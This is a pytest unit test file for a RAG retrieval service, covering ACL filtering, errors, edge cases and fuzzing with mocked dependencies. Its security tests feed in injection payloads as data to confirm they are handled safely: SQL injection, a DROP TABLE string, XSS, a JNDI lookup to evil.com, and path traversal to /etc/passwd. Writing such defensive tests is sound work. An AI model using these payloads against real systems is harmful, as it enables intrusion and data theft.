"""
Comprehensive unit tests for RetrievalService.

Test Categories:
1. Happy path tests (successful retrieval with filters)
2. ACL filtering scenarios (access control enforcement)
3. Error scenarios (service failures, empty results)
4. Edge cases (null values, boundary conditions)
5. Security tests (ACL bypass attempts, injection)
6. Performance considerations

Following Clean Architecture: test service with mocked ports.
"""
import pytest
from unittest.mock import AsyncMock, Mock, patch
from typing import List

from rag.domain.models import DocumentChunk, ItemMetadata, Query
from rag.services.retrieval_service import RetrievalService
from rag.ports.embedder import Embedder
from rag.ports.repository import ItemRepository
from rag.ports.vector_store import VectorStore


class MockEmbedder(Embedder):
    """Mock embedder for testing."""

    def embed(self, texts: list[str]) -> list[list[float]]:
        """Return mock batch embeddings."""
        return [[0.1 * i for i in range(384)] for _ in texts]

    def embed_query(self, text: str) -> list[float]:
        """Return mock query embedding."""
        return [0.1 * i for i in range(384)]

    def get_dimension(self) -> int:
        """Return mock dimension."""
        return 384


@pytest.fixture
def mock_embedder():
    """Create mock embedder."""
    return MockEmbedder()


@pytest.fixture
def mock_vector_store():
    """Create async mock vector store."""
    mock = AsyncMock(spec=VectorStore)
    return mock


@pytest.fixture
def mock_repository():
    """Create async mock repository."""
    mock = AsyncMock(spec=ItemRepository)
    return mock


@pytest.fixture
def retrieval_service(mock_vector_store, mock_repository, mock_embedder):
    """Create RetrievalService with mocked dependencies."""
    return RetrievalService(
        vector_store=mock_vector_store,
        repository=mock_repository,
        embedder=mock_embedder,
    )


def create_test_chunk(item_id: str, chunk_id: int, text: str, score: float = 0.9) -> DocumentChunk:
    """Helper to create test document chunks."""
    metadata = ItemMetadata(
        item_id=item_id,
        path=f"/test/{item_id}",
        kind="page",
        title=f"Test {item_id}",
        lang="en",
    )
    return DocumentChunk(
        item_id=item_id,
        chunk_id=chunk_id,
        text=text,
        metadata=metadata,
        score=score,
    )


class TestHappyPath:
    """Test successful retrieval scenarios."""

    @pytest.mark.asyncio
    async def test_retrieve_without_acl_filter_success(
        self, retrieval_service, mock_vector_store
    ):
        """Test retrieval without ACL filtering."""
        # Arrange
        query = Query(text="test query", top_k=5, client_id="tenant-1")
        expected_chunks = [
            create_test_chunk("item1", 0, "chunk 1", 0.95),
            create_test_chunk("item2", 0, "chunk 2", 0.90),
        ]
        mock_vector_store.search.return_value = expected_chunks

        # Act
        result = await retrieval_service.retrieve(query, use_acl_filter=False)

        # Assert
        assert result == expected_chunks
        assert len(result) == 2
        mock_vector_store.search.assert_called_once()

    @pytest.mark.asyncio
    async def test_retrieve_with_acl_filter_success(
        self, retrieval_service, mock_repository, mock_vector_store
    ):
        """Test retrieval with ACL filtering."""
        # Arrange
        query = Query(text="test query", kind="page", top_k=3, client_id="tenant-1")
        accessible_ids = ["item1", "item2", "item3"]
        mock_repository.get_accessible_item_ids.return_value = accessible_ids

        all_chunks = [
            create_test_chunk("item1", 0, "accessible 1", 0.95),
            create_test_chunk("item2", 0, "accessible 2", 0.90),
            create_test_chunk("item999", 0, "not accessible", 0.85),
        ]
        mock_vector_store.search.return_value = all_chunks

        # Act
        result = await retrieval_service.retrieve(query, use_acl_filter=True)

        # Assert
        assert len(result) == 2  # item999 filtered out
        assert all(chunk.item_id in accessible_ids for chunk in result)
        assert result[0].item_id == "item1"
        assert result[1].item_id == "item2"

    @pytest.mark.asyncio
    async def test_retrieve_with_kind_filter(
        self, retrieval_service, mock_vector_store
    ):
        """Test retrieval with kind filter."""
        # Arrange
        query = Query(text="test query", kind="page", top_k=5, client_id="tenant-1")
        mock_vector_store.search.return_value = []

        # Act
        await retrieval_service.retrieve(query, use_acl_filter=False)

        # Assert
        call_kwargs = mock_vector_store.search.call_args[1]
        assert call_kwargs["kind_filter"] == "page"
        assert call_kwargs["client_filter"] == "tenant-1"

    @pytest.mark.asyncio
    async def test_retrieve_with_lang_filter(
        self, retrieval_service, mock_vector_store
    ):
        """Test retrieval with language filter."""
        # Arrange
        query = Query(text="test query", lang="fr", top_k=5, client_id="tenant-1")
        mock_vector_store.search.return_value = []

        # Act
        await retrieval_service.retrieve(query, use_acl_filter=False)

        # Assert
        call_kwargs = mock_vector_store.search.call_args[1]
        assert call_kwargs["lang_filter"] == "fr"
        assert call_kwargs["client_filter"] == "tenant-1"

    @pytest.mark.asyncio
    async def test_retrieve_with_combined_filters(
        self, retrieval_service, mock_vector_store
    ):
        """Test retrieval with multiple filters."""
        # Arrange
        query = Query(text="test query", kind="page", lang="en", top_k=5, client_id="tenant-1")
        mock_vector_store.search.return_value = []

        # Act
        await retrieval_service.retrieve(query, use_acl_filter=False)

        # Assert
        call_kwargs = mock_vector_store.search.call_args[1]
        assert call_kwargs["kind_filter"] == "page"
        assert call_kwargs["client_filter"] == "tenant-1"
        assert call_kwargs["lang_filter"] == "en"

    @pytest.mark.asyncio
    async def test_retrieve_returns_top_k_results(
        self, retrieval_service, mock_vector_store
    ):
        """Test retrieval returns exactly top_k results."""
        # Arrange
        query = Query(text="test query", top_k=3, client_id="tenant-1")
        chunks = [create_test_chunk(f"item{i}", 0, f"chunk {i}") for i in range(10)]
        mock_vector_store.search.return_value = chunks

        # Act
        result = await retrieval_service.retrieve(query, use_acl_filter=False)

        # Assert
        assert len(result) == 3  # Only top_k returned


class TestACLFiltering:
    """Test ACL filtering scenarios."""

    @pytest.mark.asyncio
    async def test_acl_filtering_removes_unauthorized_chunks(
        self, retrieval_service, mock_repository, mock_vector_store
    ):
        """Test ACL post-filtering removes unauthorized items."""
        # Arrange
        query = Query(text="test", top_k=5, client_id="tenant-1")
        accessible_ids = ["item1", "item3"]  # Only 2 accessible
        mock_repository.get_accessible_item_ids.return_value = accessible_ids

        chunks = [
            create_test_chunk("item1", 0, "authorized"),
            create_test_chunk("item2", 0, "unauthorized"),
            create_test_chunk("item3", 0, "authorized"),
            create_test_chunk("item4", 0, "unauthorized"),
        ]
        mock_vector_store.search.return_value = chunks

        # Act
        result = await retrieval_service.retrieve(query, use_acl_filter=True)

        # Assert
        assert len(result) == 2
        assert set(chunk.item_id for chunk in result) == {"item1", "item3"}

    @pytest.mark.asyncio
    async def test_acl_filtering_with_empty_accessible_list(
        self, retrieval_service, mock_repository, mock_vector_store
    ):
        """Test ACL filtering when user has no accessible items."""
        # Arrange
        query = Query(text="test", top_k=5, client_id="tenant-1")
        mock_repository.get_accessible_item_ids.return_value = []  # No access

        chunks = [create_test_chunk("item1", 0, "text")]
        mock_vector_store.search.return_value = chunks

        # Act
        result = await retrieval_service.retrieve(query, use_acl_filter=True)

        # Assert
        assert len(result) == 0  # All filtered out

    @pytest.mark.asyncio
    async def test_acl_filtering_fetches_extra_chunks(
        self, retrieval_service, mock_repository, mock_vector_store
    ):
        """Test ACL filtering fetches 2x chunks to compensate for filtering."""
        # Arrange
        query = Query(text="test", top_k=5, client_id="tenant-1")
        mock_repository.get_accessible_item_ids.return_value = ["item1"]
        mock_vector_store.search.return_value = []

        # Act
        await retrieval_service.retrieve(query, use_acl_filter=True)

        # Assert
        call_kwargs = mock_vector_store.search.call_args[1]
        assert call_kwargs["top_k"] == 10  # 2x original top_k
        assert call_kwargs["client_filter"] == "tenant-1"

    @pytest.mark.asyncio
    async def test_acl_filtering_respects_repository_limit(
        self, retrieval_service, mock_repository, mock_vector_store
    ):
        """Test ACL filtering calls repository with correct limit."""
        # Arrange
        query = Query(text="test", kind="page", top_k=5, client_id="tenant-1")
        mock_repository.get_accessible_item_ids.return_value = []
        mock_vector_store.search.return_value = []

        # Act
        await retrieval_service.retrieve(query, use_acl_filter=True)

        # Assert
        mock_repository.get_accessible_item_ids.assert_called_once_with(
            client_id="tenant-1", project_id=None, kind="page", limit=1000
        )


class TestErrorScenarios:
    """Test error handling."""

    @pytest.mark.asyncio
    async def test_retrieve_with_empty_results(
        self, retrieval_service, mock_vector_store
    ):
        """Test retrieval with no matching documents."""
        # Arrange
        query = Query(text="nonexistent query", top_k=5, client_id="tenant-1")
        mock_vector_store.search.return_value = []

        # Act
        result = await retrieval_service.retrieve(query, use_acl_filter=False)

        # Assert
        assert result == []

    @pytest.mark.asyncio
    async def test_retrieve_when_vector_store_fails(
        self, retrieval_service, mock_vector_store
    ):
        """Test retrieval when vector store raises error."""
        # Arrange
        from rag.domain.errors import RetrievalError

        query = Query(text="test", top_k=5, client_id="tenant-1")
        mock_vector_store.search.side_effect = Exception("Vector store connection failed")

        # Act & Assert
        with pytest.raises(Exception, match="Vector store connection failed"):
            await retrieval_service.retrieve(query, use_acl_filter=False)

    @pytest.mark.asyncio
    async def test_retrieve_when_repository_fails(
        self, retrieval_service, mock_repository, mock_vector_store
    ):
        """Test retrieval when repository fails to fetch accessible IDs."""
        # Arrange
        query = Query(text="test", top_k=5, client_id="tenant-1")
        mock_repository.get_accessible_item_ids.side_effect = Exception(
            "Database connection failed"
        )

        # Act & Assert
        with pytest.raises(Exception, match="Database connection failed"):
            await retrieval_service.retrieve(query, use_acl_filter=True)

    @pytest.mark.asyncio
    async def test_retrieve_when_embedder_fails(
        self, mock_vector_store, mock_repository
    ):
        """Test retrieval when embedder fails."""
        # Arrange
        failing_embedder = Mock(spec=Embedder)
        failing_embedder.embed_query.side_effect = Exception("Embedding service down")

        service = RetrievalService(
            vector_store=mock_vector_store,
            repository=mock_repository,
            embedder=failing_embedder,
        )

        query = Query(text="test", top_k=5, client_id="tenant-1")

        # Act & Assert
        with pytest.raises(Exception, match="Embedding service down"):
            await service.retrieve(query, use_acl_filter=False)


class TestEdgeCases:
    """Test edge cases and boundary conditions."""

    @pytest.mark.asyncio
    async def test_retrieve_with_very_long_query(
        self, retrieval_service, mock_vector_store
    ):
        """Test retrieval with extremely long query text."""
        # Arrange
        long_query_text = "word " * 10000  # ~50KB query
        query = Query(text=long_query_text, top_k=5, client_id="tenant-1")
        mock_vector_store.search.return_value = []

        # Act
        result = await retrieval_service.retrieve(query, use_acl_filter=False)

        # Assert - should process without error
        assert result == []

    @pytest.mark.asyncio
    async def test_retrieve_with_unicode_query(
        self, retrieval_service, mock_vector_store
    ):
        """Test retrieval with Unicode characters in query."""
        # Arrange
        unicode_query = "Test 🚀 测试 עברית مرحبا"
        query = Query(text=unicode_query, top_k=5, client_id="tenant-1")
        mock_vector_store.search.return_value = []

        # Act
        result = await retrieval_service.retrieve(query, use_acl_filter=False)

        # Assert - should process without error
        assert result == []

    @pytest.mark.asyncio
    async def test_retrieve_with_top_k_boundary_values(
        self, retrieval_service, mock_vector_store
    ):
        """Test retrieval with boundary top_k values."""
        # Test minimum
        query_min = Query(text="test", top_k=1, client_id="tenant-1")
        mock_vector_store.search.return_value = []
        result = await retrieval_service.retrieve(query_min, use_acl_filter=False)
        assert result == []

        # Test maximum
        query_max = Query(text="test", top_k=100, client_id="tenant-1")
        result = await retrieval_service.retrieve(query_max, use_acl_filter=False)
        assert result == []

    @pytest.mark.asyncio
    async def test_retrieve_with_none_filters(
        self, retrieval_service, mock_vector_store
    ):
        """Test retrieval with None/null filter values."""
        # Arrange
        query = Query(text="test", kind=None, lang=None, top_k=5, client_id="tenant-1")
        mock_vector_store.search.return_value = []

        # Act
        await retrieval_service.retrieve(query, use_acl_filter=False)

        # Assert
        call_kwargs = mock_vector_store.search.call_args[1]
        assert call_kwargs["kind_filter"] is None
        assert call_kwargs["lang_filter"] is None
        assert call_kwargs.get("client_filter") == "tenant-1"

    @pytest.mark.asyncio
    async def test_retrieve_with_special_characters_in_kind(
        self, retrieval_service, mock_vector_store
    ):
        """Test retrieval with special characters in kind filter."""
        # Arrange
        special_kinds = ["page-type", "page_type", "page.type", "page/type"]

        for kind in special_kinds:
            query = Query(text="test", kind=kind, top_k=5, client_id="tenant-1")
            mock_vector_store.search.return_value = []

            # Act - should not crash
            await retrieval_service.retrieve(query, use_acl_filter=False)

    @pytest.mark.asyncio
    async def test_retrieve_with_chunks_missing_metadata(
        self, retrieval_service, mock_vector_store
    ):
        """Test retrieval when chunks have null/missing metadata."""
        # Arrange
        query = Query(text="test", top_k=5, client_id="tenant-1")

        # Create chunk with minimal metadata
        metadata = ItemMetadata(item_id="test", path="/test", kind="page")
        chunk = DocumentChunk(
            item_id="test",
            chunk_id=0,
            text="test text",
            metadata=metadata,
            score=0.9,
        )
        mock_vector_store.search.return_value = [chunk]

        # Act
        result = await retrieval_service.retrieve(query, use_acl_filter=False)

        # Assert
        assert len(result) == 1
        assert result[0].metadata.title is None
        assert result[0].metadata.lang is None


class TestSecurityScenarios:
    """Test security-related edge cases."""

    @pytest.mark.asyncio
    async def test_acl_bypass_attempt_via_kind_filter(
        self, retrieval_service, mock_repository, mock_vector_store
    ):
        """Test ACL bypass attempt through kind filter manipulation."""
        # Arrange
        malicious_kind = "page' OR '1'='1"  # SQL injection attempt
        query = Query(text="test", kind=malicious_kind, top_k=5, client_id="tenant-1")
        mock_repository.get_accessible_item_ids.return_value = []
        mock_vector_store.search.return_value = []

        # Act
        result = await retrieval_service.retrieve(query, use_acl_filter=True)

        # Assert - should process safely (parameterized queries prevent injection)
        assert result == []

    @pytest.mark.asyncio
    async def test_acl_enforcement_prevents_unauthorized_access(
        self, retrieval_service, mock_repository, mock_vector_store
    ):
        """Test ACL enforcement actually prevents unauthorized access."""
        # Arrange
        query = Query(text="test", top_k=5, client_id="tenant-1")
        mock_repository.get_accessible_item_ids.return_value = ["item1"]

        # Vector store returns unauthorized item
        chunks = [
            create_test_chunk("item1", 0, "authorized"),
            create_test_chunk("item999", 0, "SECRET DATA"),  # Unauthorized
        ]
        mock_vector_store.search.return_value = chunks

        # Act
        result = await retrieval_service.retrieve(query, use_acl_filter=True)

        # Assert - unauthorized data should be filtered
        assert len(result) == 1
        assert "SECRET DATA" not in result[0].text

    @pytest.mark.asyncio
    async def test_query_injection_in_text_field(
        self, retrieval_service, mock_vector_store
    ):
        """Test injection attempts in query text field."""
        # Arrange
        injection_queries = [
            "'; DROP TABLE items; --",
            "<script>alert('xss')</script>",
            "${jndi:ldap://evil.com/a}",
            "../../etc/passwd",
        ]

        for malicious_text in injection_queries:
            query = Query(text=malicious_text, top_k=5, client_id="tenant-1")
            mock_vector_store.search.return_value = []

            # Act - should process safely
            result = await retrieval_service.retrieve(query, use_acl_filter=False)

            # Assert
            assert result == []


class TestPerformanceConsiderations:
    """Test performance-related behavior."""

    @pytest.mark.asyncio
    async def test_retrieve_with_large_accessible_id_list(
        self, retrieval_service, mock_repository, mock_vector_store
    ):
        """Test retrieval with large list of accessible IDs."""
        # Arrange
        query = Query(text="test", top_k=5, client_id="tenant-1")
        large_id_list = [f"item{i}" for i in range(10000)]
        mock_repository.get_accessible_item_ids.return_value = large_id_list
        mock_vector_store.search.return_value = []

        # Act
        result = await retrieval_service.retrieve(query, use_acl_filter=True)

        # Assert - should handle large lists
        assert result == []

    @pytest.mark.asyncio
    async def test_retrieve_with_many_chunks_to_filter(
        self, retrieval_service, mock_repository, mock_vector_store
    ):
        """Test retrieval with many chunks requiring post-filtering."""
        # Arrange
        query = Query(text="test", top_k=10, client_id="tenant-1")
        accessible_ids = ["item1", "item2"]
        mock_repository.get_accessible_item_ids.return_value = accessible_ids

        # Generate many chunks, mostly unauthorized
        chunks = []
        for i in range(100):
            item_id = "item1" if i % 50 == 0 else f"unauthorized{i}"
            chunks.append(create_test_chunk(item_id, i, f"chunk {i}"))

        mock_vector_store.search.return_value = chunks

        # Act
        result = await retrieval_service.retrieve(query, use_acl_filter=True)

        # Assert - should efficiently filter
        assert len(result) <= 10
        assert all(chunk.item_id in accessible_ids for chunk in result)


class TestFuzzing:
    """Fuzzing tests with randomized inputs."""

    @pytest.mark.asyncio
    async def test_fuzz_query_variations(self, retrieval_service, mock_vector_store):
        """Test various query parameter combinations."""
        # Arrange
        fuzz_cases = [
            Query(text="a", top_k=1, client_id="tenant-1"),
            Query(text="a" * 10000, top_k=100, client_id="tenant-1"),
            Query(text="test", kind="", lang="", top_k=5, client_id="tenant-1"),
            Query(text="\n\n\n", top_k=5, client_id="tenant-1"),
            Query(text="test 🚀", kind="page", lang="en", top_k=50, client_id="tenant-1"),
        ]

        mock_vector_store.search.return_value = []

        for query in fuzz_cases:
            # Act - should not crash
            try:
                result = await retrieval_service.retrieve(query, use_acl_filter=False)
                assert isinstance(result, list)
            except Exception as e:
                pytest.fail(f"Query {query} caused exception: {e}")
